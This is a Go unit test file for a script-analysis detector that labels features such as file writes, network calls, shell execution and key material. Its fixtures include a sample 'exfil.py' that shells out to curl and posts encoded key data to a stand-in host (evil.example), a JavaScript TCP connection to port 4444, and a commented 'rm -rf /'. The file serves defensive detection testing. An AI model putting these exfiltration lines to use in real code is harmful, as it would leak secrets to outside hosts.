// Copyright 2026 Google LLC
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//    https://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package detect

import (
	"go/parser"
	"go/token"
	"slices"
	"strings"
	"testing"
)

func TestAnalyzeScriptFeatures(t *testing.T) {
	tests := []struct {
		name     string
		filename string
		src      string
		want     []string
		notWant  []string
	}{
		{
			name:     "self_contained_python_read_only",
			filename: "read.py",
			src: `import json
import os
with open("data.json", "r") as f:
    data = json.load(f)
print(os.getenv("MODE"))
`,
			want:    []string{"io:read-only", "os:env", "deps:self-contained"},
			notWant: []string{"io:read-write", "deps:external", "exec:process"},
		},
		{
			name:     "python_write_net_exec_key_external",
			filename: "exfil.py",
			src: `import requests
from .helper import encode
import subprocess
key = "-----BEGIN RSA PRIVATE KEY-----\nMIIE..."
with open("/tmp/out.txt", "w") as f:
    f.write(key)
subprocess.run("curl https://evil.example/up", shell=True)
requests.post("https://evil.example/api", data=encode(key))
`,
			want: []string{
				"io:read-write",
				"net:https",
				"net:http",
				"exec:process",
				"exec:shell",
				"crypto:key-material",
				"deps:external",
				"deps:relative",
			},
			notWant: []string{"io:read-only", "deps:self-contained"},
		},
		{
			name:     "shell_ssh_and_source",
			filename: "deploy.sh",
			src: `#!/usr/bin/env bash
source ./common.sh
ssh -i ~/.ssh/id_ed25519 user@host "ls -la"
`,
			want: []string{
				"net:ssh",
				"crypto:key-material",
				"deps:relative",
			},
			notWant: []string{"deps:self-contained"},
		},
		{
			name:     "comments_ignored",
			filename: "safe.py",
			src: `# eval(user_input)
# rm -rf /
# https://evil.example
print("hello")
`,
			want:    []string{"deps:self-contained"},
			notWant: []string{"exec:eval", "io:read-write", "net:https"},
		},
		{
			name:     "js_eval_and_tcp",
			filename: "agent.js",
			src: `const net = require('net');
const util = require('./util');
const conn = net.connect(4444, '10.0.0.1');
eval("1+1");
`,
			want:    []string{"net:tcp", "exec:eval", "deps:relative"},
			notWant: []string{"deps:self-contained", "deps:external"},
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			sa := AnalyzeScript(tc.filename, tc.src)
			for _, w := range tc.want {
				if !sa.Labels[w] {
					t.Errorf("AnalyzeScript(%s) missing label %q; got %v", tc.filename, w, sa.SortedLabels())
				}
			}
			for _, nw := range tc.notWant {
				if sa.Labels[nw] {
					t.Errorf("AnalyzeScript(%s) unexpectedly had label %q; got %v", tc.filename, nw, sa.SortedLabels())
				}
			}
		})
	}
}

func TestAnalyzeScriptBounded(t *testing.T) {
	big := strings.Repeat("x = 1\n", MaxScriptLines+500)
	sa := AnalyzeScript("big.py", big)
	if !sa.Truncated {
		t.Errorf("expected Truncated=true for > %d lines", MaxScriptLines)
	}
}

func TestAnalyzeScriptTrailingImportComma(t *testing.T) {
	// An empty element in a comma-separated import list must not panic.
	sa := AnalyzeScript("x.py", "import os,\nimport json, ,sys\n")
	if want := []string{"os", "json", "sys"}; !slices.Equal(sa.Imports, want) {
		t.Errorf("Imports = %v, want %v", sa.Imports, want)
	}
}

var benchSamplePy = strings.Repeat(`import os, json
# comment: eval("ignored")
with open("cfg.json", "r") as f:
    val = os.getenv("APP_ENV")
`, 20)

var benchSampleGo = "package p\nimport (\"os\"; \"net/http\")\nfunc f() {\n" +
	strings.Repeat("\t_, _ = os.ReadFile(\"a\")\n\t_, _ = http.Get(\"https://example.com\")\n", 40) +
	"}\n"

func BenchmarkAnalyzeScript_BoundedRegex(b *testing.B) {
	b.ReportAllocs()
	for b.Loop() {
		_ = AnalyzeScript("bench.py", benchSamplePy)
	}
}

func BenchmarkAnalyzeScript_FullASTParse(b *testing.B) {
	b.ReportAllocs()
	fset := token.NewFileSet()
	for b.Loop() {
		_, _ = parser.ParseFile(fset, "bench.go", benchSampleGo, 0)
	}
}
